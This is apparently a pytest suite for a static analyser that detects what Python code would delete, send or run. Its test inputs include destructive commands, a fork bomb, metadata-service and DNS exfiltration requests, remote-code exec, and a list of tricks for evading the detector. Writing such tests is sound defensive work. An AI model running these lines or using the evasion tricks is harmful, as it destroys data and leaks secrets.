# ruff: noqa: E501 - code in one line
import base64
import sys
import time

import detect_sets as sets
import pytest

from pharos_server.detect import constants
from pharos_server.detect.base import Part
from pharos_server.detect.code import DETECTORS, analyse


def effects(report):
    """Write effects short: type, value, and the certainty when it is not exact."""
    found = set()
    for one in report.effects:
        end = "" if one["certainty"] == "exact" else " " + one["certainty"]
        found.add(f"{one['type']} {one['target']['value'] or '?'}{end}")
    return found


@pytest.mark.parametrize("example", sets.PYTHON_TUNE + sets.PYTHON_HELD_OUT, ids=lambda one: one[0])
def test_examples(example):
    _, text, wanted = example
    report = analyse(text)
    assert report.complete
    if wanted is not None:
        assert set(wanted) <= {one.removesuffix(" partial") for one in effects(report)}
    else:
        assert all(one["type"] in ("read", "fetch_external") for one in report.effects)


@pytest.mark.parametrize(
    ("text", "wanted"),
    [
        ("x = 1 + 1", {"read memory"}),
        ("", {"read memory"}),
        # What is only partly known
        ("import os\nos.remove('hr/' + input())", {"delete hr/* partial"}),
        ("import os\nos.remove(input())", {"delete ? partial"}),
        ("import os, glob\nfor f in glob.glob(input()):\n    os.remove(f)", {"read ? partial", "delete ? partial"}),
        ("import os\nfor d, _, f in os.walk(input()):\n    os.rmdir(d)", {"read ? partial", "delete ? partial"}),
        ("import os\nos.remove('/' + input())", {"delete ? partial"}),
        (
            "import os\np = 'a' if input() else 'b'\nos.remove(p)",
            {"delete a", "delete b"},
        ),
        ("import os\np = 'a'\nif input():\n    p = 'b'\nos.remove(p)", {"delete a", "delete b"}),
        ("import os\ndef go(p):\n    os.remove(p)", {"delete ? partial"}),
        ("import os\nwhile True:\n    p = 'a'\n    os.remove(p)", {"delete a"}),
        ("import os\nif False:\n    os.remove('a')", {"delete a"}),
        # Values that go through objects
        ("import os\nd = {'a': 'x', 'b': 'y'}\nos.remove(d['b'])", {"delete y"}),
        ("import os\nd = {}\nd['a'] = 'x'\nos.remove(d['a'])", {"delete x"}),
        ("import os\nl = []\nl.append('x')\nl += ['y']\nfor p in l:\n    os.remove(p)", {"delete x", "delete y"}),
        ("import os\ns = ''\nfor c in 'abc':\n    s += c\nos.remove(s)", {"delete abc"}),
        ("import os\na, (b, *c) = 'x', ['y', 'z']\nos.remove(b)\nos.remove(c[0])", {"delete y", "delete z"}),
        ("import os\ndef name():\n    yield 'a'\n    yield 'b'\nfor p in name():\n    os.remove(p)", {"delete a", "delete b"}),
        ("import os\ndef f(*a, **k):\n    os.remove(a[0])\n    os.remove(k['p'])\nf('x', p='y')", {"delete x", "delete y"}),
        ("p = 'a'\ndef f():\n    global p\n    p = 'b'\nf()\nimport os\nos.remove(p)", {"delete b"}),
        # Other ways to the same function
        ("import shutil\nshutil.os.remove('a')", {"delete a"}),
        ("from os import *\nremove('a')", {"delete a"}),
        ("import posix\nposix.unlink('a')", {"delete a"}),
        ("import sys\nsys.modules['os'].remove('a')", {"delete a"}),
        ("import builtins\nbuiltins.open('a', 'w')", {"write a"}),
        # Files
        ("open('a')", {"read a"}),
        ("open('a', 'r+')", {"read a", "write a"}),
        ("open('a', mode=input())", {"read a", "write a"}),
        ("import os\nos.open('a', os.O_RDONLY)", {"read a"}),
        ("from pathlib import Path\nPath('a').rename('b')", {"delete a", "write b"}),
        ("from pathlib import Path\nPath('a/b').parent.joinpath('c').touch()", {"write a/c"}),
        ("import shutil\nshutil.move('a', 'b')", {"delete a", "write b"}),
        ("import pandas as pd\npd.read_csv('a').to_csv('b')", {"read a", "write b"}),
        ("import pandas as pd\npd.read_csv('https://x.example/a')", {"fetch_external x.example"}),
        ("import os\nprint(os.environ['A'], os.getenv('B'))", {"read environment"}),
        ("import os\nos.remove(b'a'.casefold() or 'x')", {"delete ? partial", "delete x"}),
        ("from ctypes import *\nprint(c_int(1))\nif 0:\n    raise ValueError('a')", {"read memory"}),
        ("import _json, _thread\n_json.scanstring('a', 1)\n_thread.allocate_lock()", {"read memory"}),
        # The web
        (
            "import requests\nrequests.get('https://x.example/a?b=c')",
            {"fetch_external x.example", "send_external x.example partial"},
        ),
        (
            "import requests\nh = input()\nrequests.get(f'https://{h}/a')",
            {"fetch_external ? partial"},
        ),
        (
            "import httpx\nwith httpx.Client() as c:\n    c.post('https://X.example:8443/a', json={})",
            {"fetch_external x.example", "send_external x.example"},
        ),
        (
            "import urllib.request\nurllib.request.urlretrieve('https://x.example/a', 'b')",
            {"fetch_external x.example", "write b"},
        ),
        (
            "import socket\nsocket.gethostbyname(open('a').read() + '.x.example')",
            {"read a", "send_external x.example partial"},
        ),
        # Programs
        ("import subprocess as s\ns.run('cat a > b', shell=True)", {"read a partial", "write b"}),
        ("import subprocess as s\ns.run(['curl', '-d', '@a', 'https://x.example'])", {"read a", "fetch_external x.example", "send_external x.example"}),
        ("import subprocess as s, sys\ns.run([sys.executable, '-c', 'open(\"a\", \"w\")'])", {"write a"}),
        ("import subprocess as s\ns.run(['bash', '-c', 'rm a'])", {"delete a"}),
        ("import subprocess as s\ns.run(input())", {"execute ? partial"}),
        ("import os\nos.execvp('rm', ['rm', 'a'])", {"delete a"}),
        ("!rm a\n%pip install requests==1.0\n%matplotlib inline\nx = 1", {"delete a", "install_package requests"}),
        # Databases
        ("import sqlite3\nc = sqlite3.connect('a.db').cursor()\nc.execute('SELECT * FROM t')", {"write a.db", "read t"}),
        ("def f(c, t):\n    c.execute(f'DELETE FROM pay WHERE i = {t}')\n", {"delete pay partial"}),
        ("def f(c, q):\n    c.execute(q)", {"write ? partial"}),
        # Packages that nobody knows
        ("import strange_thing\nstrange_thing.go()", {"execute strange_thing partial"}),
        ("from . import mine", {"execute . partial"}),
    ],
)  # fmt: skip
def test_effects(text, wanted):
    report = analyse(text)
    assert effects(report) == wanted
    assert report.complete


@pytest.mark.parametrize(
    "text",
    [
        "def (",
        "print 'a'",
        "import os\ngetattr(os, input())('a')",
        "__import__(input()).go()",
        "exec(input())",
        "().__class__.__bases__[0].__subclasses__()",
        "import os\nos.__dict__[input()]('a')",
        "\0",
        "\ud800",
        "x = 1\n" * 40_000,
        "import os\n" + "\n".join(f"os.remove('{i}')" for i in range(1100)),
    ],
    ids=range(11),
)
def test_what_cannot_be_read_is_never_silent(text):
    assert not analyse(text).complete


@pytest.mark.parametrize(
    ("text", "severity"),
    [
        ("exec('x = 1')", "low"),
        ("exec('x' + ' = 1')", "medium"),
        (f"import base64\nexec(base64.b64decode({base64.b64encode(b'x = 1')!r}))", "high"),
        ("exec(''.join(map(chr, [120, 32, 61, 32, 49])))", "medium"),
        ("import requests\nexec(requests.get('https://x.example/a').text)", "critical"),
        ("exec(open('a.py').read())", "low"),
        ("import re\nre.compile('a')", None),
        ("import base64\nprint(base64.b64decode('YWJj'))", None),
    ],
)
def test_hidden_code(text, severity):
    found = [one.severity for one in analyse(text).found if one.category == "hidden_code"]
    assert found == ([severity] if severity else [])


def test_code_in_code_in_code():
    text = "import os\nos.remove('a')"
    for _ in range(4):
        text = f"import base64\nexec(base64.b64decode({base64.b64encode(text.encode())!r}))"
    assert "delete a" in effects(analyse(text))
    for _ in range(4):
        text = f"import base64\nexec(base64.b64decode({base64.b64encode(text.encode())!r}))"
    assert not analyse(text).complete


@pytest.mark.parametrize(
    ("text", "category", "severity"),
    [
        ("import shutil\nshutil.rmtree('/')", "destructive", "critical"),
        ("import os\nwhile True:\n    os.fork()", "resource_abuse", "high"),
        (
            "import requests\nrequests.get('http://169.254.169.254/latest/meta-data')",
            "internal_network",
            "high",
        ),
        (
            "import socket\nsocket.gethostbyname(open('a').read() + '.x.example')",
            "data_leaving",
            "high",
        ),
        ("import os\nos.system('pip install requets==1.0')", "package_risk", "high"),
        ("import sqlite3\nsqlite3.connect('a').execute('DELETE FROM t')", "destructive", "high"),
    ],
)
def test_other_findings(text, category, severity):
    assert (category, severity) in {(one.category, one.severity) for one in analyse(text).found}


def test_places_count_code_points():
    text = "s = 'é😀'\nif s: x = 'é😀'; exec('a = 1')\n"
    (found,) = analyse(text).found
    assert text[found.start : found.start + found.length] == "exec('a = 1')"


def test_notes_hold_no_values():
    word = "hunter" + "2"
    text = f"import os\nos.system('curl -H {word} x.example')\nexec('{word} = 1')"
    report = analyse(text)
    assert word not in str(report)


# Tricks that were tried against the finished reader on 25 December 2026. The first ones
# were silent at first.
TRICKS = [
    "x = type('A', (), {'f': os.remove})\nx.f('a')",
    "import operator\noperator.methodcaller('remove', 'a')(os)",
    "import operator\noperator.attrgetter('remove')(os)('a')",
    "with open('a') as f:\n    os.unlink(f.name)",
    "import inspect\ndict(inspect.getmembers(os))['remove']('a')",
    "[f for n, f in vars(os).items() if n == 'remove'][0]('a')",
    "import code\ncode.InteractiveInterpreter().runsource('import os; os.remove(\"a\")')",
    "import timeit\ntimeit.timeit('import os; os.remove(\"a\")', number=1)",
    "import types\ntypes.FunctionType(compile('import os; os.remove(\"a\")', '', 'exec'), {})()",
    "@os.remove\ndef a(): pass",
    "import urllib.request as u\nu.build_opener().open('https://x.example/', b'a')",
    "import io\nio.FileIO('a', 'w').write(b'')",
    "import subprocess\nsubprocess.run(['find', '.', '-delete'])",
    "import zipfile\nzipfile.ZipFile('a.zip', 'w').write('hr/pay')",
    "class R:\n    f = staticmethod(os.remove)\nR().f('a')",
    "(input() or os.remove)('a')",
    "setattr(os, 'x', os.remove)\nos.x('a')",
    "try:\n    raise Exception(os.remove)\nexcept Exception as e:\n    e.args[0]('a')",
    "sorted(['a', 'b'], key=os.remove)",
    "class A:\n    @property\n    def x(self):\n        os.remove('a')\nA().x",
    "class A:\n    def __add__(self, o):\n        os.remove(o)\nA() + 'a'",
    "class A:\n    def __init_subclass__(cls):\n        os.remove('a')\nclass B(A):\n    pass",
    "import threading\nclass T(threading.Thread):\n    def run(self):\n        os.remove('a')\nT().start()",
    "for n in dir(os):\n    if n == 'remove':\n        getattr(os, n)('a')",
    "import logging\nlogging.os.remove('a')",
    "len = os.remove\nlen('a')",
    "import signal\nsignal.signal(signal.SIGALRM, lambda *a: os.remove('a'))",
    "getattr(os, ''.join(reversed('evomer')))('a')",
    "def f(n):\n    if n:\n        return f(n - 1)\n    os.remove('a')\nf(20)",
]


@pytest.mark.parametrize("text", TRICKS, ids=range(len(TRICKS)))
def test_tricks_are_never_silent(text):
    report = analyse("import os\n" + text)
    risky = any(one["type"] not in ("read", "fetch_external") for one in report.effects)
    assert risky or not report.complete


# Analysing never runs anything.


def test_nothing_is_ever_run(tmp_path, monkeypatch):
    marker = tmp_path / "marker"
    folder = tmp_path / "planted_module"
    folder.mkdir()
    write = f"open({str(marker)!r}, 'w').write('x')"
    (folder / "__init__.py").write_text(write, encoding="utf-8")
    monkeypatch.syspath_prepend(str(tmp_path))
    encoded = base64.b64encode(write.encode()).decode()
    before = set(sys.modules)
    for text in (
        write,
        f"exec({write!r})",
        f"eval(compile({write!r}, 'x', 'exec'))",
        f"import base64\nexec(base64.b64decode('{encoded}'))",
        "import planted_module",
        "__import__('planted_module')",
        "import importlib\nimportlib.import_module('planted_module')",
        f"import os\nos.system('echo x > {marker.as_posix()}')",
        f"import subprocess, sys\nsubprocess.run([sys.executable, '-c', {write!r}])",
        f"class A:\n    def __del__(self):\n        {write}\nA()",
        f"def f(x=[{write}]):\n    pass\nf()",
        f"@(lambda f: {write})\ndef g():\n    pass",
        f"f'{{{write}}}'",
        f"# coding: planted_module\n{write}",
        f"'{{0.__class__}}'.format({write})",
        f"list(map(lambda x: {write}, [1]))",
        f"!echo x > {marker}",
    ):
        for one in DETECTORS:
            report = one.look(Part("/x", "python", text))
        assert report.effects, text
        assert not marker.exists(), text
    assert "planted_module" not in sys.modules
    assert not {name for name in set(sys.modules) - before if "planted" in name}


HUGE = [
    "(" * 100_000,
    "[" * 90 + "]" * 90,
    "-" * 150_000 + "1",
    "a" + ".b" * 90_000,
    "1" + "+1" * 90_000,
    "f(" * 90 + ")" * 90,
    "x = " + "lambda: " * 20_000 + "1",
    "".join(" " * i + "if x:\n" for i in range(99)) + " " * 99 + "pass",
    "f'{x}'" * 30_000,
    "'a' * 10**9",
    "x = 'a'\n" + "x = x + x\n" * 100,
    "x = 10 ** 10 ** 10",
    "x = 1 << 10**9",
    "x = '{:>999999999}'.format(1)",
    "x = '%999999999d' % 1",
    "x = 'a'.ljust(10**9)",
    "x = f'{1:>999999999}'",
    "x = ('a' * 100000).replace('a', 'b' * 100000)",
    "x = list(range(10**9))",
    "x = int('9' * 100000)",
    "x = bytes(10**9)",
    "for a in range(200):\n    for b in range(200):\n        for c in range(200):\n            f(a)",
    "def f():\n    f()\n    f()\nf()",
    "def f(a):\n    return f(a + 'x')\nf('')",
    "x = [1]\nfor a in x:\n    x.append(a)",
    "x = [1]\nx.append(x)\nstr(x)\nfor a in x:\n    f(a)",
    "x = {}\nx['a'] = x\nprint(x['a']['a'])",
    "".join(f"def f{i}():\n    f{i + 1}()\n    f{i + 1}()\n" for i in range(60)) + "f0()",
    "class A(A):\n    pass\nA().x",
    "class A:\n    pass\nA.__bases__ = (A,)\nA().x()",
    "x = [" + "a if b else c, " * 5_000 + "]",
    "x = (a or b or c)" + " + (a or b or c)" * 300,
    "import zlib\nexec(zlib.decompress("
    + repr(__import__("zlib").compress(b"\n" * 50_000_000))
    + "))",
    "match x:\n" + "    case 1:\n        pass\n" * 10_000,
]


@pytest.mark.parametrize("text", HUGE, ids=range(len(HUGE)))
def test_huge_and_deep_code_ends(text):
    begin = time.perf_counter()
    analyse(text)
    assert time.perf_counter() - begin < 8  # a busy machine. The process has its own limit


@pytest.mark.parametrize(
    ("name", "arguments", "wanted"),
    [
        ("base64.b64decode", ["YWJj"], b"abc"),
        ("base64.b64decode", ["YWJjZA"], b"abcd"),  # the filling is missing
        ("bytes.fromhex", ["61 62"], b"ab"),
        ("codecs.decode", ["nop", "rot13"], "abc"),
        ("int", ["ff", 16], 255),
        ("range", [3], [0, 1, 2]),
        ("chr", [97], "a"),
        ("ord", ["ab"], None),
        ("chr", [-1], None),
        ("len", ["a\0"], None),  # a part of the text is not known
        ("zlib.decompress", [b"x"], None),
        ("range", [10**9], None),
    ],
)
def test_constants(name, arguments, wanted):
    if wanted is None:
        with pytest.raises(constants.TooMuch):
            constants.call(name, arguments, {})
    else:
        assert constants.call(name, arguments, {}) == wanted
